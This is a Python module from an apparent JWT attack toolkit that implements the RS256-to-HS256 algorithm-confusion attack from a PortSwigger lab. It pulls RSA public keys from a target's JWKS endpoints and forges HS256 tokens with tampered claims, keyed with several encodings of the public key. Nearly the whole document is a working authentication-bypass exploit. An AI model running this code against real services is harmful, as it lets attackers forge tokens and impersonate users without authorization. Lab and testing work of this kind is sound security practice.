"""G. Algorithm confusion, public key exposed (PortSwigger Lab 7).

The server verifies RS256 with an RSA public key that is *also reachable* (JWKS
endpoint). We forge an HS256 token and use the PUBLIC KEY BYTES as the HMAC
secret. If the server naively passes the same key material to an HMAC verify,
it accepts our token.

Byte-exactness of the PEM is the whole game -> we try every plausible encoding.
"""
from __future__ import annotations

import json

import httpx

from .. import keys as K
from ..jwt_codec import JWT
from .base import Attack, Candidate, Context


def fetch_rsa_public_keys(ctx: Context) -> list["object"]:
    """Try known JWKS endpoints; return RSA public keys found."""
    found = []
    for path in ctx.jwks_paths:
        url = ctx.base_url.rstrip("/") + path
        try:
            r = ctx.client.get(url, timeout=15)
        except Exception:
            continue
        if r.status_code != 200:
            continue
        try:
            doc = r.json()
        except Exception:
            continue
        keys = doc.get("keys", [doc]) if isinstance(doc, dict) else []
        for jwk in keys:
            if isinstance(jwk, dict) and jwk.get("kty") == "RSA" and "n" in jwk and "e" in jwk:
                try:
                    found.append(K.jwk_to_rsa_public(jwk))
                    ctx.say(f"[algo-confusion] recovered RSA public key from {url}")
                except Exception:
                    pass
    return found


def _payload(jwt: JWT, ctx: Context) -> dict:
    payload = dict(jwt.payload)
    if ctx.tamper_claims:
        payload.update(ctx.tamper_claims)
    return payload


def forge_from_public_keys(pub_keys, jwt: JWT, ctx: Context, attack_name: str) -> list[Candidate]:
    out: list[Candidate] = []
    for pub in pub_keys:
        for label, pem in K.pem_variants(pub):
            header = dict(jwt.header)
            header["alg"] = "HS256"
            header.pop("jwk", None)
            header.pop("jku", None)
            forged = JWT(header=header, payload=_payload(jwt, ctx))
            token = forged.resign(alg="HS256", key=pem)
            out.append(Candidate(token=token, attack=attack_name,
                                 note=f"HS256 keyed with public PEM [{label}]"))
    return out


class AlgoConfusion(Attack):
    name = "algo-confusion"
    description = "RS256->HS256 confusion using the exposed public key as HMAC secret."

    def applicable(self, jwt: JWT, ctx: Context) -> bool:
        return jwt.alg.upper().startswith(("RS", "PS")) or jwt.alg == ""

    def forge(self, jwt: JWT, ctx: Context) -> list[Candidate]:
        pub_keys = fetch_rsa_public_keys(ctx)
        if not pub_keys:
            ctx.say("[algo-confusion] no exposed JWKS/public key found")
            return []
        return forge_from_public_keys(pub_keys, jwt, ctx, self.name)
